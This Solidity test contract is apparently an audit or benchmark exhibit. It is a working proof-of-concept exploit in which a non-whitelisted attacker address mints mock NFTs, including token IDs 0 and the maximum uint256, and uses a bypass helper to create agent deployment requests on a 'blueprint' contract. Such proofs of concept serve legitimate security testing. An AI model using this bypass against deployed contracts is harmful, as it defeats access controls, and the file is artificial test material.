// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L05_r1 is ExhibitHarness {
    function _setupNFT(address attacker) private returns (MockERC721 nft) {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 0);
        nft.mint(attacker, type(uint256).max);
        nft.mint(attacker, 1);
    }

    function _createWithNFT(address attacker, bytes32 pid, uint256 tokenId) private returns (bytes32) {
        vm.prank(attacker);
        return blueprint.createAgentWithNFT(pid, "base64Proposal", address(0), "serverURL", tokenId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xB0B);
        _setupNFT(attacker);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes memory data0 = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            bytes32(uint256(0x1001)),
            "base64Proposal",
            address(0),
            "serverURL",
            uint256(0)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data0);
        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "tokenId 0 agent not created"
        );

        bytes32 reqMax = _createWithNFT(attacker, bytes32(uint256(0x1002)), type(uint256).max);
        assertTrue(reqMax != bytes32(0), "max tokenId agent not created");

        bytes32 reqNormal = _createWithNFT(attacker, bytes32(uint256(0x1003)), uint256(1));
        assertTrue(reqNormal != bytes32(0), "normal tokenId agent not created");

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
    }
}
